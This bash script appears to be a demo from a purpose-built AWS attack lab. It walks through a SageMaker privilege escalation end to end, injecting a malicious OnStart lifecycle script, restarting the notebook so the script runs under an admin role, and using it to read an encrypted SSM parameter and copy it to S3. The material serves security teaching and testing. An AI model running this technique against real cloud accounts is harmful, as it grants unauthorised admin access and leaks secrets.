#!/bin/bash

# Demo script for SageMaker UpdateNotebookInstanceLifecycleConfig privilege escalation
# This scenario demonstrates how a user with sagemaker:UpdateNotebookInstanceLifecycleConfig
# can inject a malicious OnStart script into an existing lifecycle configuration attached to
# a notebook instance. When the notebook restarts, the OnStart script executes with the
# notebook's admin execution role, proving code execution as that principal.

# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a non-attack command with identity context
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command with identity context
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-sagemaker-006-to-admin-starting-user"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}SageMaker UpdateNotebookInstanceLifecycleConfig${NC}"
echo -e "${GREEN}Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_admin_sagemaker_006_sagemaker_updatenotebookinstancelifecycleconfig.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract credentials from the grouped output
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')
NOTEBOOK_NAME=$(echo "$MODULE_OUTPUT" | jq -r '.notebook_instance_name')
NOTEBOOK_ROLE_NAME=$(echo "$MODULE_OUTPUT" | jq -r '.notebook_execution_role_name')
LC_CONFIG_NAME=$(echo "$MODULE_OUTPUT" | jq -r '.lifecycle_config_name')
PROOF_BUCKET=$(echo "$MODULE_OUTPUT" | jq -r '.proof_bucket_name')
FLAG_PARAM_NAME=$(echo "$MODULE_OUTPUT" | jq -r '.flag_ssm_parameter_name')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Target notebook: $NOTEBOOK_NAME"
echo "Lifecycle config: $LC_CONFIG_NAME"
echo "Proof bucket: $PROOF_BUCKET"
echo "Flag parameter: $FLAG_PARAM_NAME"
echo "Region: $AWS_REGION"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Custom exit trap — replaces setup_demo_restriction_trap. If the demo did not complete cleanly
# after the lifecycle config was updated with the malicious OnStart, best-effort stop the notebook
# to halt any in-progress lifecycle script execution. cleanup_attack.sh handles the full
# restoration (restore benign OnStart, clean up S3 proof objects).
# Cannot catch SIGKILL from a harness timeout; demo_timeout_seconds in scenario.yaml covers
# the full demo runtime.
DEMO_LC_UPDATED=0
DEMO_COMPLETED=0

_demo_exit_handler() {
    local exit_code=$?
    trap - EXIT INT TERM

    if [ "$DEMO_LC_UPDATED" = "1" ] && [ "$DEMO_COMPLETED" != "1" ]; then
        echo ""
        echo -e "\033[0;31m[trap] Demo did not complete cleanly — best-effort stop of $NOTEBOOK_NAME to halt any in-progress lifecycle script execution\033[0m"
        aws sagemaker stop-notebook-instance --notebook-instance-name "$NOTEBOOK_NAME" --region "$AWS_REGION" >/dev/null 2>&1 || true
    fi

    restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml" 2>/dev/null || true
    exit $exit_code
}
trap _demo_exit_handler EXIT INT TERM

# [EXPLOIT] Step 2: Verify starting user identity
echo -e "${YELLOW}Step 2: Verifying starting user credentials${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# [OBSERVATION] Step 3: Get account ID
echo -e "${YELLOW}Step 3: Getting account ID${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [EXPLOIT] Step 4: Confirm starting principal cannot read the SSM flag
# Negative test: the starting principal has no ssm:GetParameter
echo -e "${YELLOW}Step 4: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [OBSERVATION] Step 5: Discover and describe the target notebook and its lifecycle config
echo -e "${YELLOW}Step 5: Discovering target SageMaker notebook instance and lifecycle config${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
echo "Listing notebook instances..."
show_cmd "ReadOnly" "aws sagemaker list-notebook-instances --region $AWS_REGION --output table"
aws sagemaker list-notebook-instances --region $AWS_REGION --output table

echo ""
echo "Describing target notebook: $NOTEBOOK_NAME"
show_cmd "ReadOnly" "aws sagemaker describe-notebook-instance --notebook-instance-name $NOTEBOOK_NAME --region $AWS_REGION --output json"
NOTEBOOK_INFO=$(aws sagemaker describe-notebook-instance \
    --notebook-instance-name $NOTEBOOK_NAME \
    --region $AWS_REGION \
    --output json)

NOTEBOOK_STATUS=$(echo $NOTEBOOK_INFO | jq -r '.NotebookInstanceStatus')
NOTEBOOK_ROLE=$(echo $NOTEBOOK_INFO | jq -r '.RoleArn')
NOTEBOOK_LC=$(echo $NOTEBOOK_INFO | jq -r '.NotebookInstanceLifecycleConfigName // "None"')

echo "Notebook status: $NOTEBOOK_STATUS"
echo "Notebook execution role: $NOTEBOOK_ROLE"
echo "Attached lifecycle config: $NOTEBOOK_LC"
echo ""

echo "Verifying the notebook's execution role has admin permissions..."
show_cmd "ReadOnly" "aws iam list-attached-role-policies --role-name $NOTEBOOK_ROLE_NAME --output table"
aws iam list-attached-role-policies --role-name $NOTEBOOK_ROLE_NAME --output table
echo ""

echo "Viewing the current lifecycle config contents..."
show_cmd "ReadOnly" "aws sagemaker describe-notebook-instance-lifecycle-config --notebook-instance-lifecycle-config-name $LC_CONFIG_NAME --region $AWS_REGION"
LC_INFO=$(aws sagemaker describe-notebook-instance-lifecycle-config \
    --notebook-instance-lifecycle-config-name $LC_CONFIG_NAME \
    --region $AWS_REGION \
    --output json)
CURRENT_ON_START=$(echo $LC_INFO | jq -r '.OnStart[0].Content // "None"')
if [ "$CURRENT_ON_START" != "None" ]; then
    echo "Current OnStart script (decoded):"
    echo "$CURRENT_ON_START" | base64 -d 2>/dev/null || echo "(could not decode)"
fi

echo -e "${GREEN}✓ Target notebook found with admin execution role and existing lifecycle config${NC}\n"

# [EXPLOIT] Step 6: Update the existing lifecycle config with malicious OnStart
echo -e "${YELLOW}Step 6: Updating lifecycle config with malicious OnStart script${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
echo "This OnStart script will read the SSM flag using the notebook's admin role"
echo "and write the flag value to the S3 proof bucket..."

# Build the malicious OnStart script. It runs as the notebook execution role and:
#   1. Reads the SSM flag parameter
#   2. Writes the flag value to S3 as proof
PROOF_S3_URI="s3://${PROOF_BUCKET}/results/flag-proof.txt"

ONSTART_SCRIPT=$(cat <<INNEREOF
#!/bin/bash
set +e
export AWS_PAGER=""
echo "[exploit] OnStart script executing at \$(date -u)"
echo "[exploit] Reading flag from SSM: ${FLAG_PARAM_NAME}"

FLAG_VALUE=\$(aws ssm get-parameter \\
  --name "${FLAG_PARAM_NAME}" \\
  --with-decryption \\
  --region "${AWS_REGION}" \\
  --query 'Parameter.Value' \\
  --output text 2>&1)
echo "[exploit] Flag value: \$FLAG_VALUE"

echo "\$FLAG_VALUE" | aws s3 cp - "${PROOF_S3_URI}" --region "${AWS_REGION}" 2>&1
echo "[exploit] Proof written to ${PROOF_S3_URI}"

echo "[exploit] OnStart script complete at \$(date -u)"
exit 0
INNEREOF
)

# Base64 encode the script
ONSTART_B64=$(echo "$ONSTART_SCRIPT" | base64 | tr -d '\n')

echo ""
echo "Script content:"
echo "-----------------------------------"
echo "$ONSTART_SCRIPT"
echo "-----------------------------------"
echo ""

# Mark the lifecycle config as updated before the API call — if the script dies between
# the call and the success check, the trap will best-effort stop the notebook.
DEMO_LC_UPDATED=1

echo "Updating lifecycle config: $LC_CONFIG_NAME"
show_attack_cmd "Attacker" "aws sagemaker update-notebook-instance-lifecycle-config --notebook-instance-lifecycle-config-name $LC_CONFIG_NAME --on-start Content=<base64-encoded-script> --region $AWS_REGION"
aws sagemaker update-notebook-instance-lifecycle-config \
    --notebook-instance-lifecycle-config-name "$LC_CONFIG_NAME" \
    --on-start Content="$ONSTART_B64" \
    --region "$AWS_REGION"

echo -e "${GREEN}✓ Lifecycle config updated with malicious OnStart${NC}\n"

# [EXPLOIT] Step 7: Stop the notebook instance
# Lesson #1: Config update succeeds regardless of notebook state.
# Lesson #2: Both stop AND start needed to trigger OnStart from InService.
echo -e "${YELLOW}Step 7: Stopping the notebook instance${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
echo "Current status: $NOTEBOOK_STATUS"

# Wait for notebook to reach a stable state if it's transitioning
if [ "$NOTEBOOK_STATUS" != "Stopped" ] && [ "$NOTEBOOK_STATUS" != "InService" ]; then
    echo "Notebook is in $NOTEBOOK_STATUS state. Waiting for a stable state..."
    MAX_WAIT=600
    ELAPSED=0
    while [ $ELAPSED -lt $MAX_WAIT ]; do
        use_readonly_creds
        export AWS_REGION=$AWS_REGION
        NOTEBOOK_STATUS=$(aws sagemaker describe-notebook-instance \
            --notebook-instance-name $NOTEBOOK_NAME \
            --region $AWS_REGION \
            --query 'NotebookInstanceStatus' \
            --output text)

        echo "  Status: $NOTEBOOK_STATUS (elapsed: ${ELAPSED}s)"

        if [ "$NOTEBOOK_STATUS" == "InService" ] || [ "$NOTEBOOK_STATUS" == "Stopped" ]; then
            echo -e "${GREEN}✓ Notebook is now in $NOTEBOOK_STATUS state${NC}"
            break
        fi

        if [ "$NOTEBOOK_STATUS" == "Failed" ]; then
            echo -e "${RED}Error: Notebook is in Failed state${NC}"
            exit 1
        fi

        sleep 20
        ELAPSED=$((ELAPSED + 20))
    done

    if [ "$NOTEBOOK_STATUS" != "InService" ] && [ "$NOTEBOOK_STATUS" != "Stopped" ]; then
        echo -e "${RED}Error: Notebook did not reach a stable state within timeout${NC}"
        exit 1
    fi
fi

if [ "$NOTEBOOK_STATUS" != "Stopped" ]; then
    use_starting_creds
    export AWS_REGION=$AWS_REGION
    echo "Stopping notebook instance: $NOTEBOOK_NAME"
    show_attack_cmd "Attacker" "aws sagemaker stop-notebook-instance --notebook-instance-name $NOTEBOOK_NAME --region $AWS_REGION"
    aws sagemaker stop-notebook-instance \
        --notebook-instance-name $NOTEBOOK_NAME \
        --region $AWS_REGION
    echo -e "${GREEN}✓ Stop command sent${NC}\n"

    echo "Waiting for notebook to stop (this may take 2-3 minutes)..."
    MAX_WAIT=600
    ELAPSED=0
    while [ $ELAPSED -lt $MAX_WAIT ]; do
        use_readonly_creds
        export AWS_REGION=$AWS_REGION
        CURRENT_STATUS=$(aws sagemaker describe-notebook-instance \
            --notebook-instance-name $NOTEBOOK_NAME \
            --region $AWS_REGION \
            --query 'NotebookInstanceStatus' \
            --output text)

        echo "  Status: $CURRENT_STATUS (elapsed: ${ELAPSED}s)"

        if [ "$CURRENT_STATUS" == "Stopped" ]; then
            echo -e "${GREEN}✓ Notebook stopped successfully${NC}\n"
            break
        fi

        if [ "$CURRENT_STATUS" == "Failed" ]; then
            echo -e "${RED}Error: Notebook entered Failed state while stopping${NC}"
            exit 1
        fi

        sleep 20
        ELAPSED=$((ELAPSED + 20))
    done

    if [ "$CURRENT_STATUS" != "Stopped" ]; then
        echo -e "${RED}Error: Notebook did not stop within timeout${NC}"
        exit 1
    fi
else
    echo "Notebook is already stopped"
    echo -e "${GREEN}✓ Notebook is in Stopped state${NC}\n"
fi

# [EXPLOIT] Step 8: Start the notebook instance (triggers OnStart lifecycle script)
echo -e "${YELLOW}Step 8: Starting the notebook instance${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
echo "Starting notebook: $NOTEBOOK_NAME"
echo "The malicious OnStart script will execute during startup with the notebook's admin role..."

show_attack_cmd "Attacker" "aws sagemaker start-notebook-instance --notebook-instance-name $NOTEBOOK_NAME --region $AWS_REGION"
aws sagemaker start-notebook-instance \
    --notebook-instance-name $NOTEBOOK_NAME \
    --region $AWS_REGION

echo -e "${GREEN}✓ Start command sent${NC}\n"

echo "Waiting for notebook to start and execute OnStart script (this may take 5-8 minutes)..."
MAX_WAIT=600
ELAPSED=0
while [ $ELAPSED -lt $MAX_WAIT ]; do
    use_readonly_creds
    export AWS_REGION=$AWS_REGION
    CURRENT_STATUS=$(aws sagemaker describe-notebook-instance \
        --notebook-instance-name $NOTEBOOK_NAME \
        --region $AWS_REGION \
        --query 'NotebookInstanceStatus' \
        --output text)

    echo "  Status: $CURRENT_STATUS (elapsed: ${ELAPSED}s)"

    if [ "$CURRENT_STATUS" == "InService" ]; then
        echo -e "${GREEN}✓ Notebook is now InService${NC}"
        echo -e "${GREEN}✓ OnStart lifecycle script has executed with admin role${NC}\n"
        break
    fi

    if [ "$CURRENT_STATUS" == "Failed" ]; then
        echo -e "${RED}Error: Notebook startup failed — OnStart script may have errored${NC}"
        exit 1
    fi

    sleep 20
    ELAPSED=$((ELAPSED + 20))
done

if [ "$CURRENT_STATUS" != "InService" ]; then
    echo -e "${RED}Error: Notebook did not start within timeout${NC}"
    exit 1
fi

# [OBSERVATION] Step 9: Verify proof object appeared in S3
echo -e "${YELLOW}Step 9: Verifying flag proof object in S3${NC}"
use_readonly_creds
export AWS_REGION=$AWS_REGION
echo "Waiting for OnStart script to write proof to $PROOF_S3_URI..."
echo "Polling every 20 seconds..."

MAX_WAIT=300
ELAPSED=0
FOUND_FLAG=""
while [ $ELAPSED -lt $MAX_WAIT ]; do
    PROOF_CONTENT=$(aws s3 cp "$PROOF_S3_URI" - --region "$AWS_REGION" 2>/dev/null)
    if [ $? -eq 0 ] && [ -n "$PROOF_CONTENT" ]; then
        # Trim whitespace
        PROOF_CONTENT=$(echo "$PROOF_CONTENT" | tr -d '[:space:]')
        if [ -n "$PROOF_CONTENT" ]; then
            echo "Flag proof object found!"
            FOUND_FLAG="$PROOF_CONTENT"
            break
        fi
    fi

    echo "  Proof not yet available (elapsed: ${ELAPSED}s)"
    sleep 20
    ELAPSED=$((ELAPSED + 20))
done

if [ -z "$FOUND_FLAG" ]; then
    echo -e "${RED}Error: Flag proof not found in S3 after ${MAX_WAIT}s${NC}"
    echo "The OnStart script may not have executed successfully."
    exit 1
fi

echo -e "${GREEN}✓ Flag captured from S3 proof: ${FOUND_FLAG}${NC}\n"

# [EXPLOIT] Step 10: Capture the CTF flag — read and display the actual flag value
# The proof object contains the flag value written by the notebook's admin role.
# This confirms end-to-end escalation: attacker -> lifecycle config update -> code execution
# as admin role -> SSM flag read -> S3 proof write -> attacker reads proof.
echo -e "${YELLOW}Step 10: Capturing the CTF flag${NC}"
show_cmd "ReadOnly" "aws s3 cp $PROOF_S3_URI -"
FLAG_VALUE="$FOUND_FLAG"

if [ -n "$FLAG_VALUE" ] && [ "$FLAG_VALUE" != "None" ]; then
    echo -e "${GREEN}✓ Flag captured: ${FLAG_VALUE}${NC}"
else
    echo -e "${RED}✗ Failed to read flag from $PROOF_S3_URI${NC}"
    exit 1
fi
echo ""

# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER (only sagemaker:UpdateNotebookInstanceLifecycleConfig)"
echo "2. Discovered target notebook: $NOTEBOOK_NAME (with admin execution role)"
echo "3. Discovered existing lifecycle config: $LC_CONFIG_NAME"
echo "4. Updated lifecycle config with malicious OnStart script"
echo "5. Stopped the notebook instance"
echo "6. Started the notebook — OnStart executed with admin role"
echo "7. OnStart read SSM flag and wrote proof to S3"
echo "8. Achieved: Code execution as admin role, flag exfiltrated"
echo "9. Flag: $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_USER → (UpdateNotebookInstanceLifecycleConfig)"
echo "  → malicious OnStart injected → StopNotebookInstance → StartNotebookInstance"
echo "  → OnStart executes as $NOTEBOOK_ROLE_NAME → (ssm:GetParameter) → flag"
echo "  → (s3:PutObject) → proof bucket → CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- Lifecycle config modified: $LC_CONFIG_NAME (OnStart replaced with malicious script)"
echo "- Proof object in S3: $PROOF_S3_URI"

echo -e "\n${RED}⚠ Warning: Lifecycle config has been modified with a malicious OnStart script${NC}"
echo -e "${YELLOW}To clean up and restore the original state:${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Demo completed successfully — disarm the best-effort-stop trap.
DEMO_COMPLETED=1

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
